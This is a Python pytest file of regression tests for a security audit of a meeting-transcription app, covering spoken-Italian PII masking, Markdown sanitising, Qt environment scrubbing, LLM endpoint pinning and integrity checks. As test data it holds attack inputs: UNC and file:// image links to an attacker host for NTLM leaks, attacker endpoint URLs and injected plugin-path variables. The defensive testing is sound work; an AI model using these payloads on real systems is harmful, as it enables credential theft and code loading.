"""Regression tests for the findings of security audit #1 (see SECURITY.md §5).
Each test reproduces the original attack or failure and proves it no longer works."""

import os
import sqlite3 as plain_sqlite
import subprocess
import sys
import wave
from pathlib import Path

import pytest

from conftest import FIXTURES, ROOT, TEST_KEY, VOSK_MODEL, needs_model
from src.pii import PiiMasker
from src.spoken import normalize_spoken, numbers_to_digits, parse_number


# --- A1. PII masking on real speech-to-text output -------------------------------------


@pytest.mark.parametrize(
    "word,value",
    [("zero", 0), ("tre", 3), ("tré", 3), ("dodici", 12), ("ventuno", 21), ("trentotto", 38), ("trentatre", 33),
     ("novantanove", 99), ("cento", 100), ("centotto", 108), ("centottanta", 180), ("trecentotrentatre", 333),
     ("cinquecento", 500), ("mille", 1000), ("milleduecento", 1200), ("duemilaventisei", 2026)],
)
def test_parse_italian_number_words(word, value):
    assert parse_number(word) == value


@pytest.mark.parametrize("word", ["casa", "trentaventi", "uno2", "", "centocasa", "settembre"])
def test_non_numbers_are_not_parsed(word):
    assert parse_number(word) is None


def test_runs_are_joined_and_layout_preserved():
    text = "[00:01] Io: ho una domanda\n[00:05] Altri: tre tre tre, uno due\nfine"
    assert numbers_to_digits(text) == "[00:01] Io: ho una domanda\n[00:05] Altri: 333, 12\nfine"


def test_articles_alone_stay_words():
    assert numbers_to_digits("un caffè e una pizza per uno") == "un caffè e una pizza per uno"


def test_spoken_email_is_rebuilt():
    assert normalize_spoken("scrivi a mario punto rossi chiocciola gmail punto com grazie") == (
        "scrivi a mario.rossi@gmail.com grazie"
    )
    assert normalize_spoken("anna trattino bianchi chiocciola acme punto co punto uk") == "anna-bianchi@acme.co.uk"


@pytest.mark.parametrize(
    "spoken",
    [
        "il numero è trecentotrentatre uno due tre quattro cinque sei sette",
        "chiamami al tre tre tre, uno due tre, quattro cinque sei sette",
        "la mail è mario punto rossi chiocciola gmail punto com",
        "abito in via roma dodici",
        "il codice è ottanta zero uno cinquecento uno",
    ],
)
def test_spoken_pii_is_masked(spoken):
    masked = PiiMasker().mask(spoken).text
    assert "[" in masked, masked
    for leak in ("333", "1234567", "mario", "gmail", "roma 12", "80015001", "trecento", "chiocciola"):
        assert leak not in masked, (leak, masked)


@pytest.mark.parametrize(
    "written", ["+39 333 123 4567", "333-123-4567", "0039 333 1234567", "02 1234 5678", "IT60 X054 2811 1010 0000 0123 456"]
)
def test_written_formats_with_separators_are_masked(written):
    masked = PiiMasker().mask(f"riferimento {written} ok").text
    assert masked.startswith("riferimento [") and masked.endswith("] ok"), masked


@needs_model
def test_dictated_pii_from_real_audio_is_masked():
    """The exact case that leaked in audit #1: real Vosk output of dictated PII."""
    from src.asr import VoskStream

    stream = VoskStream(VOSK_MODEL)
    parts = []
    with wave.open(str(FIXTURES / "pii_dettata_it.wav")) as w:
        while chunk := w.readframes(4000):
            r = stream.accept(chunk)
            if r and r.is_final:
                parts.append(r.text)
    last = stream.flush()
    if last:
        parts.append(last.text)
    transcript = " ".join(parts)
    assert "chiocciola" in transcript  # sanity: this is raw spoken-form ASR output

    masked = PiiMasker().mask(transcript)
    for leak in ("trecentotrentatre", "333", "mario punto", "gmail", "chiocciola", "via roma"):
        assert leak not in masked.text, (leak, masked.text)
    kinds = {t.strip("[]").rsplit("_", 1)[0] for t in masked.mapping}
    assert {"TEL", "EMAIL", "INDIRIZZO"} <= kinds


# --- A2. No resource loading from untrusted Markdown (NTLM leak via UNC) ---------------


UNC_NOTES = "# Note\n\n![logo](file://attacker.invalid/share/x.png)\n\n![](//attacker.invalid/s/y.png)\n<img src='\\\\attacker.invalid\\z.png'>\n"


def test_sanitize_markdown_removes_images_and_html():
    from src.summarize import sanitize_markdown

    clean = sanitize_markdown(UNC_NOTES)
    assert "attacker.invalid" not in clean
    assert "[immagine rimossa: logo]" in clean


def test_safe_browser_loads_nothing(qtbot):
    from src.ui import SafeTextBrowser

    b = SafeTextBrowser()
    qtbot.addWidget(b)
    b.setMarkdown(UNC_NOTES)  # raw, unsanitized: the browser itself must refuse
    b.show()
    qtbot.wait(50)
    assert b.blocked, "sanity: the document did reference resources"
    from PyQt5.QtCore import QUrl
    from PyQt5.QtGui import QTextDocument

    assert b.loadResource(QTextDocument.ImageResource, QUrl("file://attacker.invalid/share/x.png")) is None


def test_main_window_uses_safe_browsers(qtbot, store):
    from src import ui

    w = ui.MainWindow(store, "model")
    qtbot.addWidget(w)
    assert isinstance(w.ai_view, ui.SafeTextBrowser)
    assert isinstance(w.transcript_view, ui.SafeTextBrowser)


def test_llm_notes_are_sanitized_before_storage(monkeypatch, memory_keyring):
    import httpx

    from src import summarize

    memory_keyring.set_password("Minutia", "openrouter-api-key", "k")
    reply = '{"titolo": "<b>X</b>", "riassunto": "vedi ![a](file://attacker.invalid/s/a.png)"}'
    monkeypatch.setattr(
        summarize.httpx,
        "post",
        lambda url, **kw: httpx.Response(200, json={"choices": [{"message": {"content": reply}}]}, request=httpx.Request("POST", url)),
    )
    title, md, _ = summarize.NotesService().generate("Io: ciao")
    assert "attacker.invalid" not in md and title == "X"


# --- A3. Qt code-loading environment variables -----------------------------------------


def test_scrub_removes_qt_code_paths(monkeypatch):
    import main

    env = {"QT_PLUGIN_PATH": r"C:\evil", "QML2_IMPORT_PATH": r"C:\evil", "QT_QPA_PLATFORM_PLUGIN_PATH": r"C:\evil", "PATH": "x"}
    monkeypatch.setattr(main, "FROZEN", False)
    removed = main.scrub_qt_environment(env)
    assert set(removed) == {"QT_PLUGIN_PATH", "QML2_IMPORT_PATH", "QT_QPA_PLATFORM_PLUGIN_PATH"}
    assert env == {"PATH": "x"}


def test_scrub_keeps_bundle_paths_when_frozen(monkeypatch):
    import main

    monkeypatch.setattr(main, "FROZEN", True)
    monkeypatch.setattr(main.sys, "_MEIPASS", r"C:\Program Files\Minutia\_internal", raising=False)
    env = {"QT_PLUGIN_PATH": r"C:\Program Files\Minutia\_internal\PyQt5\Qt5\plugins", "QML_IMPORT_PATH": r"C:\evil"}
    main.scrub_qt_environment(env)
    assert "QT_PLUGIN_PATH" in env and "QML_IMPORT_PATH" not in env


def test_env_file_cannot_set_arbitrary_variables(tmp_path):
    import main

    env_file = tmp_path / ".env"
    env_file.write_text("OPENROUTER_MODEL=m\nQT_PLUGIN_PATH=C:\\evil\nPYTHONPATH=C:\\evil\nPATH=C:\\evil\n", encoding="utf-8")
    env = {}
    ignored = main.load_env_file(env_file, env)
    assert env == {"OPENROUTER_MODEL": "m"}
    assert set(ignored) == {"QT_PLUGIN_PATH", "PYTHONPATH", "PATH"}


def test_qt_ignores_injected_plugin_path_end_to_end(tmp_path):
    """Real Qt in a child process: QT_PLUGIN_PATH set by an attacker is not used."""
    evil = tmp_path / "evilplugins"
    evil.mkdir()
    code = (
        "import sys; sys.path.insert(0, sys.argv[1]); import main; main.scrub_qt_environment();"
        "import os; os.environ['QT_QPA_PLATFORM']='offscreen';"
        "from PyQt5.QtWidgets import QApplication; a = QApplication([]);"
        "print(any('evilplugins' in p for p in a.libraryPaths()))"
    )
    env = {**os.environ, "QT_PLUGIN_PATH": str(evil)}
    out = subprocess.run([sys.executable, "-I", "-c", code, str(ROOT)], env=env, capture_output=True, text=True, check=True)
    assert out.stdout.strip() == "False", out.stderr


# --- A4. LLM endpoint pinned to OpenRouter ---------------------------------------------


@pytest.mark.parametrize("url", ["https://openrouter.ai/api/v1", "https://eu.openrouter.ai/api/v1", "https://OpenRouter.ai:443/api/v1"])
def test_openrouter_endpoints_allowed(url):
    from src.summarize import check_endpoint

    check_endpoint(url)


@pytest.mark.parametrize(
    "url",
    [
        "https://attacker.example/v1",
        "https://openrouter.ai.attacker.example/v1",
        "https://attacker.example/openrouter.ai",
        "https://user:pw@openrouter.ai/api/v1",
        "https://openrouter.ai:8443/api/v1",
        "http://openrouter.ai/api/v1",
        "file:///C:/x",
    ],
)
def test_other_endpoints_refused(url, monkeypatch):
    from src.summarize import OpenRouter

    monkeypatch.setenv("OPENROUTER_BASE_URL", url)
    with pytest.raises(ValueError):
        OpenRouter()


# --- A5. Release integrity anchor ------------------------------------------------------


def test_manifest_hash_pinned_in_code_matches():
    import hashlib

    from src.integrity import MANIFEST, MANIFEST_SHA256

    assert hashlib.sha256(MANIFEST.read_bytes()).hexdigest() == MANIFEST_SHA256


@needs_model
def test_consistently_tampered_model_and_manifest_refused(tmp_path):
    """Attacker swaps a model file AND rewrites the manifest to match: still refused."""
    import json
    import shutil

    from src.integrity import IntegrityError, build_manifest, verify_model

    model = tmp_path / "model"
    shutil.copytree(VOSK_MODEL, model)
    (model / "conf" / "model.conf").write_text("--evil\n")
    forged = tmp_path / "forged_manifest.json"
    forged.write_text(json.dumps(build_manifest(model)), encoding="utf-8")
    with pytest.raises(IntegrityError, match="Manifest"):
        verify_model(model, manifest_path=forged)


def test_build_signs_every_unsigned_pe():
    script = (ROOT / "scripts" / "build.ps1").read_text(encoding="utf-8")
    assert '-Include *.exe, *.dll, *.pyd' in script
    assert "Unsigned or broken PE files left" in script
    assert "NonExportable" in script


# --- A6. Migration cannot lose data ----------------------------------------------------


def _plain_db(path: Path, title="segreto"):
    conn = plain_sqlite.connect(path)
    conn.executescript(
        "CREATE TABLE meetings (id INTEGER PRIMARY KEY AUTOINCREMENT, title TEXT NOT NULL, started_at TEXT NOT NULL,"
        " duration_s REAL DEFAULT 0, user_notes TEXT DEFAULT '', notes_md TEXT DEFAULT '');"
    )
    conn.execute("INSERT INTO meetings(title, started_at) VALUES (?, '2026-01-01')", (title,))
    conn.commit()
    conn.close()


def test_failed_swap_restores_original(tmp_path, monkeypatch):
    from src import store as store_mod

    db = tmp_path / "m.db"
    _plain_db(db)
    real_replace = os.replace
    calls = {"n": 0}

    def flaky(src, dst):
        calls["n"] += 1
        if calls["n"] == 2:  # moving the encrypted copy into place fails
            raise OSError("disk full")
        return real_replace(src, dst)

    monkeypatch.setattr(store_mod.os, "replace", flaky)
    with pytest.raises(OSError):
        store_mod.encrypt_existing(db, TEST_KEY)
    conn = plain_sqlite.connect(db)
    assert conn.execute("SELECT title FROM meetings").fetchone()[0] == "segreto"  # original intact
    conn.close()


def test_interrupted_migration_is_recovered(tmp_path):
    from src.store import Store

    db = tmp_path / "m.db"
    _plain_db(db)
    os.replace(db, tmp_path / "m.db.plain")  # crash right after step 3a
    s = Store(db, TEST_KEY)
    assert s.meetings()[0]["title"] == "segreto"
    s.close()
    assert not (tmp_path / "m.db.plain").exists()


# --- A7. Keyring backend must be Credential Manager ------------------------------------


def test_insecure_keyring_backend_is_refused(memory_keyring):
    from src import secrets_store

    with pytest.raises(secrets_store.InsecureKeyring):
        secrets_store.require_secure_backend()  # the in-memory test backend is not WinVault


@pytest.mark.skipif(sys.platform != "win32", reason="Windows only")
def test_winvault_backend_is_accepted(monkeypatch):
    from keyring.backends.Windows import WinVaultKeyring

    from src import secrets_store

    monkeypatch.setattr(secrets_store.keyring, "get_keyring", lambda: WinVaultKeyring())
    secrets_store.require_secure_backend()


# --- A8. Clipboard -------------------------------------------------------------------------


def test_copy_uses_private_clipboard(qtbot, store, monkeypatch):
    from src import ui

    copied = []
    monkeypatch.setattr(ui.winclip, "copy_private", copied.append)
    w = ui.MainWindow(store, "model")
    qtbot.addWidget(w)
    w._new_meeting()
    store.update(w.current_id, notes_md="# riservato")
    w._copy_notes()
    assert copied == ["# riservato"]
